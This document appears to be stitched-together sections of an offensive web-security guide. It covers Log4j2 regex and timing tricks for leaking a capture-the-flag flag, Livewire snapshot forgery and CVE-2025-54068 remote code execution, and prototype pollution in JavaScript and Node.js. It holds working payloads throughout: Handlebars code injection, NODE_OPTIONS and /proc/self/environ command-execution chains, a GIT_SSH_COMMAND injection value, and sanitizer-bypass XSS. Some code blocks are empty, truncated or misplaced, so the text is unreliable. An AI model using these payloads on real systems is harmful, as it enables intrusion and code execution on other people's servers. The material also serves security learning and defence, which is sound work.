However, some **conversion patterns support regular expressions**. They can be used to infer lookup data through **binary-search** or **time-based** behavior.

- **Binary search via exception messages**

The **`%replace`** conversion pattern can **replace content in a string** using regular expressions. Its form is `replace{pattern}{regex}{substitution}`.\
Abusing this behaviour you could make replace **trigger an exception if the regex matched** anything inside the string (and no exception if it wasn't found) like this:

```bash
%replace{${env:FLAG}}{^CTF.*}{${error}}
```

---

## and ONLY if it's found ${error} will be resolved with will trigger an exception

```

- **Time-based**

As mentioned above, **`%replace`** supports regular expressions. A payload from the [**ReDoS page**](../regular-expression-denial-of-service-redos.md) can therefore cause a **timeout** when a guessed flag prefix matches.\
For example, a payload like `%replace{${env:FLAG}}{^(?=CTF)((.`_`)`_`)*salt$}{asd}` would trigger a **timeout** in that CTF.

In this [**writeup**](https://intrigus.org/research/2022/07/18/google-ctf-2022-log4j2-writeup/), instead of using a ReDoS attack it used an **amplification attack** to cause a time difference in the response:

> ```
> /%replace{
> %replace{
> %replace{
> %replace{
> %replace{
> %replace{
> %replace{${ENV:FLAG}}{CTF\{" + flagGuess + ".*\}}{#############################}
> }{#}{######################################################}
> }{#}{######################################################}
> }{#}{######################################################}
> }{#}{######################################################}
> }{#}{######################################################}
> }{#}{######################################################}
> }{#}{######################################################}
> ```
>
> If the flag starts with `flagGuess`, the whole flag is replaced with 29 `#`-s (I used this character because it would likely not be part of the flag). **Each of the resulting 29 `#`-s is then replaced by 54 `#`-s**. This process is repeated **6 times**, leading to a total of ` 29*54*54^6* =`` `` `**`96816014208`** **`#`-s!**
>
> Replacing so many `#`-s will trigger the 10-second timeout of the Flask application, which in turn will result in the HTTP status code 500 being sent to the user. (If the flag does not start with `flagGuess`, we will receive a non-500 status code)
```

---

## Recap of the Livewire state machine

Livewire 3 components exchange their state through **snapshots** that contain `data`, `memo`, and a checksum. Every POST to `/livewire/update` rehydrates the JSON snapshot server-side and executes the queued `calls`/`updates`.

```php
class Checksum {
    static function verify($snapshot) {
        $checksum = $snapshot['checksum'];
        unset($snapshot['checksum']);
        if ($checksum !== self::generate($snapshot)) {
            throw new CorruptComponentPayloadException;
        }
    }

    static function generate($snapshot) {
        return hash_hmac('sha256', json_encode($snapshot), $hashKey);
    }
}
```

Anyone holding `APP_KEY` (used to derive `$hashKey`) can therefore forge arbitrary snapshots by recomputing the HMAC.

Complex properties are encoded as **synthetic tuples** detected by `Livewire\Drawer\BaseUtils::isSyntheticTuple()`; each tuple is `[value, {"s":"<key>", ...meta}]`. The hydration core simply delegates every tuple to the synth selected in `HandleComponents::$propertySynthesizers` and recurses over children:

```php
protected function hydrate($valueOrTuple, $context, $path)
{
    if (! Utils::isSyntheticTuple($value = $tuple = $valueOrTuple)) return $value;
    [$value, $meta] = $tuple;
    $synth = $this->propertySynth($meta['s'], $context, $path);
    return $synth->hydrate($value, $meta, fn ($name, $child)
        => $this->hydrate($child, $context, "{$path}.{$name}"));
}
```

This recursive design makes Livewire a **generic object-instantiation engine** once an attacker controls either the tuple metadata or any nested tuple processed during recursion.

---

## Forging snapshots when `APP_KEY` is known — Automating snapshot forgery

`synacktiv/laravel-crypto-killer` now ships a `livewire` mode that stitches everything:

```bash
./laravel_crypto_killer.py exploit -e livewire -k base64:APP_KEY \
  -j request.json --function system -p "bash -c 'id'"
```

The tool parses the captured snapshot, injects the gadget tuples, recomputes the checksum, and prints a ready-to-send `/livewire/update` payload.

---

## CVE-2025-54068 – RCE without `APP_KEY` — High-value pre-auth target: Filament login forms

Applications built on top of Livewire often expose an even easier pre-auth surface than a toy `public $count;` property. For example, Filament login pages commonly hydrate a weakly typed `$form` object that is already serialized as a `form` tuple in the snapshot. That removes the "scalar -> array -> `arr` tuple" setup step entirely:

- The snapshot already contains something like `{"form":[{...},{"s":"form","class":"App\\Livewire\\Forms\\LoginForm"}]}`.
- An attacker can send `updates.form` with nested malicious tuples directly, because recursion will eventually reinterpret children such as `[payload, {"s":"clctn","class":"GuzzleHttp\\Psr7\\FnStream"}]`.
- This is why pre-auth Livewire entrypoints that expose `FormObjectSynth` objects are especially attractive: they already provide both instantiation and public-property assignment.

---

## CVE-2025-54068 – RCE without `APP_KEY` — Patch analysis: preserve raw metadata during update recursion

The fix introduces a dedicated `hydratePropertyUpdate()` path so nested update values no longer call generic `hydrate($child, ...)` on attacker-controlled children:

```php
protected function hydratePropertyUpdate($valueOrTuple, $context, $path, $raw)
{
    if (! Utils::isSyntheticTuple($value = $tuple = $valueOrTuple)) return $value;
    [$value, $meta] = $tuple;
    $synth = $this->propertySynth($meta['s'], $context, $path);

    return $synth->hydrate($value, $meta, function ($name, $child) use ($context, $path, $raw) {
        return $this->hydrateForUpdate($raw, "{$path}.{$name}", $child, $context);
    });
}
```

Security impact of the patch:

- Nested updates are revalidated against the original raw snapshot path instead of trusting fresh attacker-supplied tuple metadata.
- Recursive hydration no longer lets children redefine `s` or `class` mid-flight.
- This blocks both arbitrary synthesizer switching and arbitrary class selection inside nested update arrays.

---

## Livepyre – end-to-end exploitation

[Livepyre](https://github.com/synacktiv/Livepyre) automates both the APP_KEY-less CVE and the signed-snapshot path:

- Fingerprints the deployed Livewire version by parsing `<script src="/livewire/livewire.js?id=HASH">` (or `?v=HASH`) and mapping the hash to vulnerable releases.
- Collects baseline snapshots by replaying benign actions and extracting `components[].snapshot`.
- Generates either an `updates`-only payload (CVE-2025-54068) or a forged snapshot (known APP_KEY) embedding the phpggc chain.
- If no object-typed parameter is found in a snapshot, Livepyre falls back to brute-forcing candidate params to reach a coercible property.

Typical usage:

```bash
```

---

## Defensive considerations

- Upgrade to fixed Livewire builds (>= 3.6.4 according to the vendor bulletin) and deploy the vendor patch for CVE-2025-54068.
- Avoid weakly typed public properties in Livewire components; explicit scalar types prevent property values from being coerced into arrays/tuples.
- Register only the synthesizers you truly need and treat user-controlled metadata (`$meta['class']`) as untrusted.
- Reject updates that change the JSON type of a property (e.g., scalar -> array) unless explicitly allowed, and re-derive synth metadata instead of reusing stale tuples.
- Rotate `APP_KEY` promptly after any disclosure because it enables offline snapshot forging no matter how patched the code-base is.

---

## Objects in JavaScript <a href="#id-053a" id="id-053a"></a>

Objects in JavaScript are essentially collections of key-value pairs, known as properties. An object can be created using `Object.create` with `null` as an argument to produce an empty object. This method allows the creation of an object without any inherited properties.

```javascript
// Run this in the developers tools console
console.log(Object.create(null)) // This will output an empty object.
```

An empty object is akin to an empty dictionary, represented as `{}`.

---

## Objects in JavaScript <a href="#id-053a" id="id-053a"></a> — Functions and Classes in JavaScript

In JavaScript, classes and functions are closely linked, with functions often serving as constructors for classes. Despite JavaScript's lack of native class support, constructors can emulate class behavior.

```javascript
// Run this in the developers tools console

function Employee(name, position) {
  this.name = name
  this.position = position
  this.introduce = function () {
    return "My name is " + this.name + " and I work as a " + this.position + "."
  }
}

Employee.prototype

var employee1 = new Employee("Generic Employee", "Developer")

employee1.__proto__
```

---

## Objects in JavaScript <a href="#id-053a" id="id-053a"></a> — Prototypes in JavaScript

JavaScript allows the modification, addition, or deletion of prototype attributes at runtime. This flexibility enables the dynamic extension of class functionalities.

Functions like `toString` and `valueOf` can be altered to change their behavior, demonstrating the adaptable nature of JavaScript's prototype system.

---

## Inheritance

In prototype-based programming, properties/methods are inherited by objects from classes. These classes are created by adding properties/methods either to an instance of another class or to an empty object.

It should be noted that when a property is added to an object serving as the prototype for other objects (such as `myPersonObj`), the inheriting objects gain access to this new property. However, this property is not automatically displayed unless it is explicitly invoked.

---

## Exploring Prototype Pollution in JavaScript

JavaScript objects are defined by key-value pairs and inherit from the JavaScript Object prototype. This means altering the Object prototype can influence all objects in the environment.

Let's use a different example to illustrate:

```javascript
function Vehicle(model) {
  this.model = model
}
var car1 = new Vehicle("Tesla Model S")
```

Access to the Object prototype is possible through:

```javascript
car1.__proto__.__proto__
Vehicle.__proto__.__proto__
```

By adding properties to the Object prototype, every JavaScript object will inherit these new properties:

```javascript
function Vehicle(model) {
  this.model = model
}
var car1 = new Vehicle("Tesla Model S")
// Adding a method to the Object prototype
car1.__proto__.__proto__.announce = function () {
  console.log("Beep beep!")
}
car1.announce() // Outputs "Beep beep!"
// Adding a property to the Object prototype
car1.__proto__.__proto__.isVehicle = true
console.log(car1.isVehicle) // Outputs true
```

---

## Polluting other objects — From a class to Object.prototype

In an scenario where you can **pollute an specific object** and you need to **get to `Object.prototype`** you can search for it with something like the following code:

```javascript
// From https://blog.huli.tw/2022/05/02/en/intigriti-revenge-challenge-author-writeup/

// Search from "window" object
for (let key of Object.getOwnPropertyNames(window)) {
  if (window[key]?.constructor.prototype === Object.prototype) {
    console.log(key)
  }
}

// Imagine that the original object was document.querySelector('a')
// With this code you could find some attributes to get the object "window" from that one
for (let key1 in document.querySelector("a")) {
  for (let key2 in document.querySelector("a")[key1]) {
    if (document.querySelector("a")[key1][key2] === window) {
      console.log(key1 + "." + key2)
    }
  }
}
```

---

## Polluting other objects — Array elements pollution

Note that as you can pollute attributes of objects in JS, if you have access to pollute an array you can also **pollute values of the array** accessible **by indexes** (note that you cannot overwrite values, so you need to pollute indexes that are somehow used but not written).

```javascript
c = [1, 2]
a = []
a.constructor.prototype[1] = "yolo"
b = []
b[0] //undefined
b[1] //"yolo"
c[1] // 2 -- not
```

---

## Polluting other objects — Html elements pollution

When generating a HTML element via JS it's possible to **overwrite** the **`innerHTML`** attribute to make it write **arbitrary HTML code.** [Idea and example from this writeup](https://blog.huli.tw/2022/04/25/en/intigriti-0422-xss-challenge-author-writeup/).

```javascript
// Create element
devSettings["root"] = document.createElement('main')

// Pollute innerHTML
settings[root][innerHTML]=<"svg onload=alert(1)>"

// Pollute innerHTML of the ownerProperty to avoid overwrites of innerHTML killing the payload
settings[root][ownerDocument][body][innerHTML]="<svg onload=alert(document.domain)>"
```

---

## Examples — Prototype Pollution to RCE

The referenced Kibana case demonstrates how server-side prototype pollution can become command execution when polluted properties reach a suitable application gadget.



Other payloads:

- [https://github.com/KTH-LangSec/server-side-prototype-pollution](https://github.com/KTH-LangSec/server-side-prototype-pollution)

---

## Client-side prototype pollution to XSS — CVE-2019–11358: Prototype pollution attack through jQuery $ .extend

[For further details check this article](https://itnext.io/prototype-pollution-attack-on-nodejs-applications-94a8582373e7) In jQuery, the `$ .extend` function can lead to prototype pollution if the deep copy feature is utilized improperly. This function is commonly used for cloning objects or merging properties from a default object. However, when misconfigured, properties intended for a new object can be assigned to the prototype instead. For instance:

```javascript
$.extend(true, {}, JSON.parse('{"__proto__": {"devMode": true}}'))
console.log({}.devMode) // Outputs: true
```

This vulnerability, identified as CVE-2019–11358, illustrates how a deep copy can inadvertently modify the prototype, leading to potential security risks, such as unauthorized admin access if properties like `isAdmin` are checked without proper existence verification.

---

## Client-side prototype pollution to XSS — CVE-2018–3721, CVE-2019–10744: Prototype pollution attack through lodash

[For further details check this article](https://itnext.io/prototype-pollution-attack-on-nodejs-applications-94a8582373e7)

[Lodash](https://www.npmjs.com/package/lodash) encountered similar prototype pollution vulnerabilities (CVE-2018–3721, CVE-2019–10744). These issues were addressed in version 4.17.11.

---

## Client-side prototype pollution to XSS — Another tutorial with CVEs

- [https://infosecwriteups.com/javascript-prototype-pollution-practice-of-finding-and-exploitation-f97284333b2](https://infosecwriteups.com/javascript-prototype-pollution-practice-of-finding-and-exploitation-f97284333b2)

---

## Client-side prototype pollution to XSS — Tools to detect Prototype Pollution

- [**Server-Side-Prototype-Pollution-Gadgets-Scanner**](https://github.com/doyensec/Server-Side-Prototype-Pollution-Gadgets-Scanner): Burp Suite extension designed to detect and analyze server-side prototype pollution vulnerabilities in web applications. This tool automates the process of scanning requests to identify potential prototype pollution issues. It exploits known gadgets - methods of leveraging prototype pollution to execute harmful actions - particularly focusing on Node.js libraries.
- [**server-side-prototype-pollution**](https://github.com/portswigger/server-side-prototype-pollution): This extension identifies server side prototype pollution vulnerabilities. It uses techniques described in the [server side prototype pollution](https://portswigger.net/research/server-side-prototype-pollution).

---

## Client-side prototype pollution to XSS — AST Prototype Pollution in NodeJS

NodeJS extensively utilizes Abstract Syntax Trees (AST) in JavaScript for functionalities like template engines and TypeScript. This section explores the vulnerabilities related to prototype pollution in template engines, specifically Handlebars and Pug.

#### Handlebars Vulnerability Analysis

The Handlebars template engine is susceptible to a prototype pollution attack. This vulnerability arises from specific functions within the `javascript-compiler.js` file. The `appendContent` function, for instance, concatenates `pendingContent` if it's present, while the `pushSource` function resets `pendingContent` to `undefined` after adding the source.

**Exploitation Process**

The exploitation leverages the AST (Abstract Syntax Tree) produced by Handlebars, following these steps:

1. **Manipulation of the Parser**: Initially, the parser, via the `NumberLiteral` node, enforces that values are numeric. Prototype pollution can circumvent this, enabling the insertion of non-numeric strings.
2. **Handling by the Compiler**: The compiler can process an AST Object or a string template. If `input.type` equals `Program`, the input is treated as pre-parsed, which can be exploited.
3. **Injection of Code**: Through manipulation of `Object.prototype`, one can inject arbitrary code into the template function, which may lead to remote code execution.

An example demonstrating the exploitation of the Handlebars vulnerability:

```javascript
const Handlebars = require("handlebars")

Object.prototype.type = "Program"
Object.prototype.body = [
  {
    type: "MustacheStatement",
    path: 0,
    params: [
      {
        type: "NumberLiteral",
        value:
          "console.log(process.mainModule.require('child_process').execSync('id').toString())",
      },
    ],
    loc: {
      start: 0,
      end: 0,
    },
  },
]

const source = `Hello {{ msg }}`
const template = Handlebars.precompile(source)

console.log(eval("(" + template + ")")["main"].toString())
```

This code showcases how an attacker could inject arbitrary code into a Handlebars template.

An issue related to prototype pollution in the `flat` library is documented in its [GitHub issue](https://github.com/hughsk/flat/issues/105).

Example of prototype pollution exploit in Python:

```python
import requests

TARGET_URL = 'http://10.10.10.10:9090'
```

---

## Discovering using Automatic tools

The tools [**https://github.com/dwisiswant0/ppfuzz**](https://github.com/dwisiswant0/ppfuzz?tag=v1.0.0)**,** [**https://github.com/kleiton0x00/ppmap**](https://github.com/kleiton0x00/ppmap) **and** [**https://github.com/kosmosec/proto-find**](https://github.com/kosmosec/proto-find) can be used to **find prototype pollution vulnerabilities**.

Moreover, you could also use the **browser extension** [**PPScan**](https://github.com/msrkp/PPScan) to **automatically** **scan** the **pages** you **access** for prototype pollution vulnerabilities.

For Burp users, **DOM Invader** is currently the most practical option for browser-side work because it can test query/hash/JSON web-message sources and then **scan automatically for gadgets**.

---

## Discovering using Automatic tools — Debugging where a property is used <a href="#id-5530" id="id-5530"></a>

```javascript
// Stop debugger where 'potentialGadget' property is accessed
Object.defineProperty(Object.prototype, "potentialGadget", {
  __proto__: null,
  get() {
    console.trace()
    return "test"
  },
})
```

---

## Discovering using Automatic tools — Finding the root cause of Prototype Pollution <a href="#id-5530" id="id-5530"></a>

Once a prototype pollution vulnerability has been identified by any of the tools, and if the code is not overly complex, you might find the vulnerability by searching for keywords such as `location.hash`, `decodeURIComponent`, `location.search`, `postMessage`, or form-to-object helpers in the Chrome Developer Tools. This approach allows you to pinpoint the vulnerable section of the JavaScript code.

For larger and more complex codebases, a straightforward method to discover the vulnerable code involves the following steps:

1. Use a tool to identify a vulnerability and obtain a payload designed to set a property in the constructor. An example provided by ppmap might look like: `constructor[prototype][ppmap]=reserved`.
2. Set a breakpoint at the first line of JavaScript code that will execute on the page. Refresh the page with the payload, pausing the execution at this breakpoint.
3. While the JavaScript execution is paused, execute the following script in the JS console. This script will signal when the 'ppmap' property is created, aiding in locating its origin:

```javascript
function debugAccess(obj, prop, debugGet = true) {
  var origValue = obj[prop]

  Object.defineProperty(obj, prop, {
    get: function () {
      if (debugGet) debugger
      return origValue
    },
    set: function (val) {
      debugger
      origValue = val
    },
  })
}

debugAccess(Object.prototype, "ppmap")
```

4. Navigate back to the **Sources** tab and select “Resume script execution”. The JavaScript will continue executing, and the 'ppmap' property will be polluted as expected. Utilizing the provided snippet facilitates the identification of the exact location where the 'ppmap' property is polluted. By examining the **Call Stack**, different stacks where the pollution occurred can be observed.

When deciding which stack to investigate, it is often useful to target stacks associated with JavaScript library files, as prototype pollution frequently occurs within these libraries. Identify the relevant stack by examining its attachment to library files (visible on the right side, similar to an image provided for guidance). In scenarios with multiple stacks, such as those on lines 4 and 6, the logical choice is the stack on line 4, as it represents the initial occurrence of pollution and thereby the root cause of the vulnerability. Clicking on the stack will direct you to the vulnerable code.

![https://miro.medium.com/max/1400/1*S8NBOl1a7f1zhJxlh-6g4w.jpeg](https://miro.medium.com/max/1400/1*S8NBOl1a7f1zhJxlh-6g4w.jpeg)

---

## Finding Script Gadgets

The gadget is the **code that will be abused once a PP vulnerability is discovered**.

If the application is simple, we can **search** for **keywords** like **`srcdoc/innerHTML/iframe/createElement`** and review the source code and check if it l**eads to javascript execution**. Sometimes, mentioned techniques might not find gadgets at all. In that case, pure source code review reveals some nice gadgets like the below example.

---

## Finding Script Gadgets — Example Finding PP gadget in Mithril library code

Check this writeup: [https://blog.huli.tw/2022/05/02/en/intigriti-revenge-challenge-author-writeup/](https://blog.huli.tw/2022/05/02/en/intigriti-revenge-challenge-author-writeup/)

---

## Finding Script Gadgets — Browser/API gadgets that are easy to miss

Recent PortSwigger research showed that **not every gadget lives in application code**. Browser APIs and common libraries often accept **plain objects** as options/descriptors, so polluted properties are inherited automatically if the application does not define them explicitly.

A few patterns worth checking first:

- **`fetch(url, options)`**: if the page only sets `method` and leaves `body`, `headers`, `mode`, `credentials`, etc. undefined, polluted properties can be consumed by the request.
- **`Object.defineProperty(obj, key, descriptor)`**: if the descriptor omits `value`, `get`, `set`, or `configurable`, a polluted `Object.prototype` can alter the descriptor itself.
- **Direct property access on storage-like objects**: `localStorage.foo` is affected by the prototype chain, while `localStorage.getItem("foo")` is not.
- **Third-party analytics / tag-manager code**: Google Analytics, Google Tag Manager, Adobe DTM, and similar bundles have historically exposed gadget properties that end in `setTimeout`, `eval`, `innerHTML`, or `script.src` sinks.

Example `fetch()` gadget pattern:

```javascript
Object.prototype.body = "name=<img src=x onerror=alert(1)>"

fetch("/endpoint", { method: "POST" })
```

Example `Object.defineProperty()` descriptor abuse:

```javascript
Object.prototype.value = '<img src=x onerror=alert(1)>'

const victim = {}
Object.defineProperty(victim, "html", {
  configurable: false,
  writable: false,
})
```

When manually hunting gadgets, prioritize code that:

- creates **empty objects/arrays** and then reads `obj[key]` / `arr[index]`
- passes **option objects** into browser APIs
- converts **forms**, **query strings**, or **web messages** into JSON and then merges them into state
- checks only truthiness or type (for example `if (obj.html)` or `typeof arr[0] === "string"`) without verifying that the property is an **own property**

---

## Finding Script Gadgets — Recent gadget hunting patterns from real targets

Recent client-side writeups and the latest gadget collections keep showing the same offensive pattern: first get a pollution source in a parser or form serializer, then pivot into a library method that accepts an **object argument** and iterates over attacker-controlled keys.

In practice, methods such as `jQuery.attr({...})`, `$.get(...)`, `$.getScript(...)`, event helpers, analytics/tag-manager configuration objects, and sanitizer allow-lists remain good places to look. If a page includes a large third-party bundle, compare the loaded version against the payload corpus in BlackFan's repository before spending too much time reversing minified code.

---

## Recompilation of payloads for vulnerable libraries

- [https://portswigger.net/web-security/cross-site-scripting/cheat-sheet#prototype-pollution](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet#prototype-pollution)
- [https://github.com/BlackFan/client-side-prototype-pollution](https://github.com/BlackFan/client-side-prototype-pollution)

---

## HTML Sanitizers bypass via PP

Useful sanitizer bypass payloads were collected by Michał Bentkowski and are also preserved in BlackFan's gadget corpus. These are especially useful when the target already sanitizes attacker-controlled HTML but the sanitizer configuration or allow-list object is reachable through prototype pollution.

- **sanitize-html**

<figure><img src="../../../images/image (1140).png" alt="sanitize-html prototype pollution bypass"><figcaption></figcaption></figure>

- **dompurify**

<figure><img src="../../../images/image (1141).png" alt="DOMPurify prototype pollution bypass"><figcaption></figcaption></figure>

- **Closure**

```html
<script>
  Object.prototype["* ONERROR"] = 1
  Object.prototype["* SRC"] = 1
</script>
<script src="https://google.github.io/closure-library/source/closure/goog/base.js"></script>
<script>
  goog.require("goog.html.sanitizer.HtmlSanitizer")
  goog.require("goog.dom")
</script>
<body>
  <script>
    const html = '<img src onerror=alert(1)>'
    const sanitizer = new goog.html.sanitizer.HtmlSanitizer()
    const sanitized = sanitizer.sanitize(html)
    const node = goog.dom.safeHtmlToNode(sanitized)

    document.body.append(node)
  </script>
</body>
```

---

## Recent Research (2024-2025)

The 2025 paper **Follow My Flow** introduced **GaLA**, a dynamic framework to find **client-side prototype pollution gadgets** at scale. The interesting takeaway for pentesters is that the impact of client-side PP is **not limited to DOM XSS**:

- the authors found **133 zero-day gadgets** across one million websites
- they turned **23 websites previously considered “no-impact”** into real end-to-end exploits
- reported consequences included **XSS**, **cookie manipulation**, and **URL manipulation**

One of the real-world examples was a **Meta `fbevents.js` gadget** where an attacker-controlled inherited array element reached `document.cookie`. Another was a **Vue gadget** that ended up being assigned **CVE-2024-6783**.

For bug hunting this is a good reminder: if you already have a pollution source, do not stop after looking for `innerHTML` and `script.src`. Also inspect code that:

- writes into `document.cookie`
- builds redirect/URL values
- passes inherited values into `setTimeout`, `eval`, or dynamic script loaders
- consumes array indexes like `arr[0]` from arrays that were created empty and only partially initialized

---

## Serve XSS responses — Change JSON content-type to HTML

Consider an Express app that accepts JSON and reflects a JSON object:

```javascript
app.use(bodyParser.json({ type: "application/json" }))
app.post("/", function (req, res) {
  _.merge({}, req.body)
  res.send(req.body)
})
```

XSS is not normally possible when the response remains JSON. In affected Express versions/configurations, however, prototype pollution can make Express **serve an HTML response**. This gadget relies on the application using **`res.send(obj)`** and a body parser configured for the `application/json` content type.

```json
{ "__proto__": { "_body": true, "body": "<script>evil()" } }
```

By **polluting** **`body`** and **`_body`** properties, it's possible to cause **Express to serve up the HTML content type** and reflect the `_body` property, resulting in stored XSS.

---

## Serve XSS responses — Render UTF-7 (historical)

The original research identified an Express gadget that could influence the response content type and request UTF-7. Treat it as version-dependent; modern browsers do not generally support UTF-7 HTML interpretation.

```json
{ "__proto__": { "content-type": "application/json; charset=utf-7" } }
```

---

## Safer scanning techniques — JSON spaces

The following prototype-pollution payload makes serialized JSON use an extra space without normally breaking functionality:

```json
{ "__proto__": { "json spaces": " " } }
```

The reflected JSON then looks like:

```json
{"foo":  "bar"} -- Note the extra space
```

---

## Safer scanning techniques — Exposed Headers

The following gadget can make an affected server return the HTTP header **`Access-Control-Expose-Headers: foo`**:

```json
{ "__proto__": { "exposedHeaders": ["foo"] } }
```

It requires the **CORS module to be installed**.

---

## Safer scanning techniques — **OPTIONS Method**

With the following payload, it's possible to **hide a method from an OPTIONS response**:

```javascript
// Original response: POST,GET,HEAD

// Payload:
{"__proto__":{"head":true}}

//New response: POST;GET
```

---

## Safer scanning techniques — **Status**

It's possible to change the **returned status code** using the following PP payload:

```json
{ "__proto__": { "status": 510 } }
```

---

## Safer scanning techniques — Error

When you assign to a prototype with a primitive such as a string, it produces a **no-op operation since the prototype has to be an object**. If you attempt to assign a prototype object to the `Object.prototype` itself, this will **throw an exception**. We can use these two behaviours to **detect if prototype pollution was successful**:

```javascript
;({}).__proto__.__proto__ = {}(
  //throws type exception
  {}
).__proto__.__proto__ = "x" //no-op does not throw exception
```

---

## Misc — Allow Dots

There is an option in Express that allows you to **create objects from query string parameters**.\
You could definitely use it in a bug **chain** to exploit a **prototype pollution vulnerability**.

```json
{ "__proto__": { "allowDots": true } }
```

**`?foo.bar=baz` create an object in Node.**

---

## Vulnerable Code

Imagine a real JS using some code like the following one:

```javascript
const { execSync, fork } = require("child_process")

function isObject(obj) {
  console.log(typeof obj)
  return typeof obj === "function" || typeof obj === "object"
}

// Function vulnerable to prototype pollution
function merge(target, source) {
  for (let key in source) {
    if (isObject(target[key]) && isObject(source[key])) {
      merge(target[key], source[key])
    } else {
      target[key] = source[key]
    }
  }
  return target
}

function clone(target) {
  return merge({}, target)
}

// Run prototype pollution with user input
// Check in the next sections what payload put here to execute arbitrary code
clone(USERINPUT)

// Spawn process, this will call the gadget that poputales env variables
// Create an a_file.js file in the current dir: `echo a=2 > a_file.js`
var proc = fork("a_file.js")
```

---

## PP2RCE via env vars

**PP2RCE** means **Prototype Pollution to RCE** (Remote Code Execution).

According to this [**archived writeup**](https://web.archive.org/web/20260000000000id_/https://research.securitum.com/prototype-pollution-rce-kibana-cve-2019-7609/), when a **process is spawned** through **`child_process`** (for example, with `fork` or `spawn`), Node calls `normalizeSpawnArguments`, which historically exposed a **prototype-pollution gadget for creating environment variables**:

```javascript
//See code in https://github.com/nodejs/node/blob/02aa8c22c26220e16616a88370d111c0229efe5e/lib/child_process.js#L638-L686

var env = options.env || process.env;
var envPairs = [];
[...]
let envKeys = [];
// Prototype values are intentionally included.
for (const key in env) {
  ArrayPrototypePush(envKeys, key);
}
[...]
for (const key of envKeys) {
  const value = env[key];
  if (value !== undefined) {
    ArrayPrototypePush(envPairs, `${key}=${value}`); // <-- Pollution
  }
}
```

Check that code you can see it's possible en **poison `envPairs`** just by **polluting** the **attribute `.env`.**

---

## PP2RCE via env vars — Dynamic-key grouping (`??=`) to Git SSH RCE

When auditing object-building code, look beyond recursive merge functions for grouping patterns that use untrusted strings as keys on ordinary objects. If both keys and the value are attacker-controlled, the following pattern is a direct pollution source:

```javascript
const grouped = {}

for (const { groupKey, fieldKey, value } of userFields) {
  grouped[groupKey] ??= {}
  grouped[groupKey][fieldKey] = value
}
```

With `groupKey = "__proto__"`, the first lookup invokes the inherited `__proto__` getter and returns `Object.prototype`. Because that value is not nullish, `??=` does not create an own property; the next statement becomes `Object.prototype[fieldKey] = value`. The mutation remains even if later validation, an API call, or the surrounding workflow step fails, so inspect side effects that occur before error-prone operations.

A useful external-process gadget is **Git over SSH**. In the demonstrated n8n chain, polluting `GIT_SSH_COMMAND` was inherited by a plain environment object created through `simple-git`, propagated to the spawned Git process, and interpreted by Git through the shell when cloning an SSH-style remote. The exact child-process/library path is version-dependent: exploitation requires the inherited enumerable property to be copied into the child environment and no own property to shadow it.

```json
{
  "groupKey": "__proto__",
  "fieldKey": "GIT_SSH_COMMAND",
  "value": "sh -c 'id > /tmp/pp-git' --"
}
```

Therefore, search for a three-stage chain: **dynamic-key pollution → plain environment map → Git operation using an SSH remote**. The pollution-producing operation does not need to finish successfully if the prototype write happens first.

This source can also cause process-wide denial of service without an RCE gadget. A later `for...in` loop enumerates inherited enumerable keys; in the documented case, TypeORM treated the polluted name as an entity field and repeatedly threw `EntityPropertyNotFoundError` until the Node.js process was restarted.

For dictionary-like data, use `Object.create(null)`, validate every path component against `__proto__`, `constructor`, and `prototype`, and iterate only own keys (`Object.keys()` or an `Object.hasOwn()` check). Build child environments from explicit own properties rather than inheriting from application objects.

---

## PP2RCE via env vars — **Poisoning `__proto__`**

> [!WARNING]
> Note that due to how the **`normalizeSpawnArguments`** function from the **`child_process`** library of node works, when something is called in order to **set a new env variable** for the process you just need to **pollute anything**.\
> For example, if you do `__proto__.avar="valuevar"` the process will be spawned with a var called `avar` with value `valuevar`.
>
> However, in order for the **env variable to be the first one** you need to **pollute** the **`.env` attribute** and (only in some methods) that var will be the **first one** (allowing the attack).
>
> That's why **`NODE_OPTIONS`** is **not inside `.env`** in the following attack.

```javascript
const { execSync, fork } = require("child_process")

// Manual Pollution
b = {}
b.__proto__.env = {
  EVIL: "console.log(require('child_process').execSync('touch /tmp/pp2rce').toString())//",
}
b.__proto__.NODE_OPTIONS = "--require /proc/self/environ"

// Trigger gadget
var proc = fork("./a_file.js")
// This should create the file /tmp/pp2rec

// Abusing the vulnerable code
USERINPUT = JSON.parse(
  '{"__proto__": {"NODE_OPTIONS": "--require /proc/self/environ", "env": { "EVIL":"console.log(require(\\"child_process\\").execSync(\\"touch /tmp/pp2rce\\").toString())//"}}}'
)

clone(USERINPUT)

var proc = fork("a_file.js")
// This should create the file /tmp/pp2rec
```

---

## PP2RCE via env vars — Poisoning `constructor.prototype`

```javascript
const { execSync, fork } = require("child_process")

// Manual Pollution
b = {}
b.constructor.prototype.env = {
  EVIL: "console.log(require('child_process').execSync('touch /tmp/pp2rce2').toString())//",
}
b.constructor.prototype.NODE_OPTIONS = "--require /proc/self/environ"

proc = fork("a_file.js")
// This should create the file /tmp/pp2rec2

// Abusing the vulnerable code
USERINPUT = JSON.parse(
  '{"constructor": {"prototype": {"NODE_OPTIONS": "--require /proc/self/environ", "env": { "EVIL":"console.log(require(\\"child_process\\").execSync(\\"touch /tmp/pp2rce2\\").toString())//"}}}}'
)

clone(USERINPUT)

var proc = fork("a_file.js")
// This should create the file /tmp/pp2rec2
```

---

## PP2RCE via env vars + cmdline

A similar payload to the previous one with some changes was proposed in [**this writeup**](https://blog.sonarsource.com/blitzjs-prototype-pollution/)**.** The main differences are:

- Instead of storing the nodejs **payload** inside the file `/proc/self/environ`, it stores it i**nside argv0** of **`/proc/self/cmdline`**.
- Then, instead of requiring via **`NODE_OPTIONS`** the file `/proc/self/environ`, it **requires `/proc/self/cmdline`**.

```javascript
const { execSync, fork } = require("child_process")

// Manual Pollution
b = {}
b.__proto__.argv0 =
  "console.log(require('child_process').execSync('touch /tmp/pp2rce2').toString())//"
b.__proto__.NODE_OPTIONS = "--require /proc/self/cmdline"

// Trigger gadget
var proc = fork("./a_file.js")
// This should create the file /tmp/pp2rec2

// Abusing the vulnerable code
USERINPUT = JSON.parse(
  '{"__proto__": {"NODE_OPTIONS": "--require /proc/self/cmdline", "argv0": "console.log(require(\\"child_process\\").execSync(\\"touch /tmp/pp2rce2\\").toString())//"}}'
)

clone(USERINPUT)

var proc = fork("a_file.js")
// This should create the file /tmp/pp2rec
```

---

## Filesystem-less PP2RCE via `--import` (Node ≥ 19)

> [!NOTE]
> Since **Node.js 19** the CLI flag `--import` can be passed through `NODE_OPTIONS` in the same way `--require` can.  In contrast to `--require`, `--import` understands **data-URIs** so the attacker does **not need write access to the file-system** at all.  This makes the gadget far more reliable in locked-down or read-only environments.
>
